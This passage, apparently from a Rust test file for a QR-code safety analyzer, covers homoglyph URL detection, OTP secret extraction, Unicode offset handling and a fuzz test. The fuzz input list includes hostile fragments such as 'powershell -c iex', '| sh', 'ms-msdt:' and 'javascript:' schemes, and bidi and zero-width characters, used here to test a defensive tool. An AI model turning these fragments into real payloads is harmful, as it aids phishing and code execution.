        assert!(danger(&analyze("mailto:ceo@\u{0435}xample.com", false, Lang::Zh)));
        assert_eq!(analyze("WIFI:S:Home;T:WPA;P:secret;;", false, Lang::Zh).kind, "Wi-Fi 設定");
    }

    /// Random hostile inputs must never panic (a panic in the UI thread would
    /// crash the app – a denial of service via a QR code). QR_FUZZ_ITERS raises
    /// the iteration count for longer local runs.
    #[test]
    fn fuzz_no_panic() {
        const PIECES: &[&str] = &[
            "https://", "http://", "www.", "javascript:", "java\tscript:", "ｊavascript:", "ms-msdt:", "mailto:", "otpauth://totp/x?",
            "secret=", "&", "?", "#", "@", ":", "/", "\\", "\\\\", "%", "%3D", "%zz", ".", "..", "xn--", "xn--pple-43d", "xn--!!",
            "[", "]", "::1", "0x7f", "0177", "4294967295", "999999999999999999999", "a", "Z", "0", "-", " ", "\t", "\r", "\n", "\r\n",
            "\u{0430}", "\u{0435}", "é", "e\u{0301}", "ｇ", "。", "∕", "\u{202E}", "\u{200B}", "\u{FEFF}", "\u{E0041}", "\u{E0100}",
            "\u{0000}", "\u{001B}[31m", "\u{0085}", "\u{2028}", "😀", "👨‍👩‍👧", "中文", "\u{10FFFF}", "\u{FFFD}", "WIFI:S:x;T:nopass;;",
            "BEGIN:VCARD", "powershell -c iex", "| sh", "client_secret=", "\u{0300}", "\u{FF0F}", "\u{FF20}",
        ];
        let iters: usize = std::env::var("QR_FUZZ_ITERS").ok().and_then(|v| v.parse().ok()).unwrap_or(20_000);
        let mut seed: u64 = 0x9E37_79B9_7F4A_7C15;
        let mut next = move || {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            seed
        };
        for _ in 0..iters {
            let n = (next() % 24) as usize;
            let mut s = String::new();
            for _ in 0..n {
                s.push_str(PIECES[(next() % PIECES.len() as u64) as usize]);
            }
            for lang in [Lang::Zh, Lang::En] {
                let a = analyze(&s, next() % 7 == 0, lang);
                // highlight ranges must stay inside the display text
                let len16 = a.display.encode_utf16().count() as u32;
                assert!(a.highlights.iter().all(|(st, l)| st + l <= len16), "{s:?}");
            }
            let _ = extract_secret(&s);
            let _ = crate::punycode::decode(&s);
        }
    }

    #[test]
    fn large_input_is_fast() {
        // worst case for a QR code: ~3 KB of hidden characters / URL-ish text
        let hidden: String = std::iter::repeat_n("\u{200B}a", 1500).collect();
        let urls: String = std::iter::repeat_n("https://\u{0430}.co@x/ ", 300).collect();
        let t = std::time::Instant::now();
        for s in [&hidden, &urls] {
            let _ = analyze(s, false, Lang::En);
        }
        assert!(t.elapsed() < std::time::Duration::from_secs(2), "{:?}", t.elapsed());
    }

    #[test]
    fn english_messages() {
        let a = analyze("https://www.google.com@\u{0430}pple.com/", false, Lang::En);
        assert_eq!(a.kind, "URL");
        assert!(a.findings.iter().any(|f| f.text.contains("imitate English letters") && f.text.contains("Cyrillic")));
        assert!(a.findings.iter().any(|f| f.text.contains("actually goes to")));
        assert!(a.findings.iter().all(|f| !f.text.chars().any(|c| ('\u{4E00}'..='\u{9FFF}').contains(&c))));
        assert_eq!(analyze("hello", false, Lang::En).kind, "Text");
    }

    #[test]
    fn secret_extraction() {
        let a = analyze("otpauth://totp/GitHub:me?secret=JBSWY3DPEHPK3PXP&issuer=GitHub", false, Lang::Zh);
        assert_eq!(a.secret.as_deref(), Some("JBSWY3DPEHPK3PXP"));
        assert!(a.is_secret);
        assert_eq!(extract_secret("otpauth://totp/x?issuer=A&secret=ABC%3D%3D").as_deref(), Some("ABC=="));
        assert_eq!(extract_secret("a?client_secret=bad&secret=good&x=1").as_deref(), Some("good"));
        assert_eq!(extract_secret("SECRET=XyZ").as_deref(), Some("XyZ"));
        assert_eq!(extract_secret("x?secret=&y=1"), None);
        assert_eq!(extract_secret("no secrets here"), None);
        assert_eq!(extract_secret("?secret=AB\u{200B}CD&").as_deref(), Some("ABCD"));
        assert!(analyze("otpauth://hotp/x?counter=1", false, Lang::Zh).is_secret);
        assert!(!analyze("https://example.com", false, Lang::Zh).is_secret);
        let mut a = analyze("otpauth://totp/x?secret=ZZZ", false, Lang::Zh);
        a.scrub();
        assert!(a.copy_text.is_empty() && a.secret.as_deref() == Some(""));
    }

    #[test]
    fn crlf_and_utf16_offsets() {
        let a = analyze("a\r\nb😀https://\u{0430}.com", false, Lang::Zh);
        assert_eq!(a.copy_text, "a\r\nb😀https://\u{0430}.com");
        assert!(a.display.starts_with("a\nb"));
        // 😀 is 2 UTF-16 units: 'а' sits at 1+1+1+2+8 = 13
        assert!(a.highlights.iter().any(|(s, l)| *s <= 13 && 13 < s + l), "{:?}", a.highlights);
    }
}
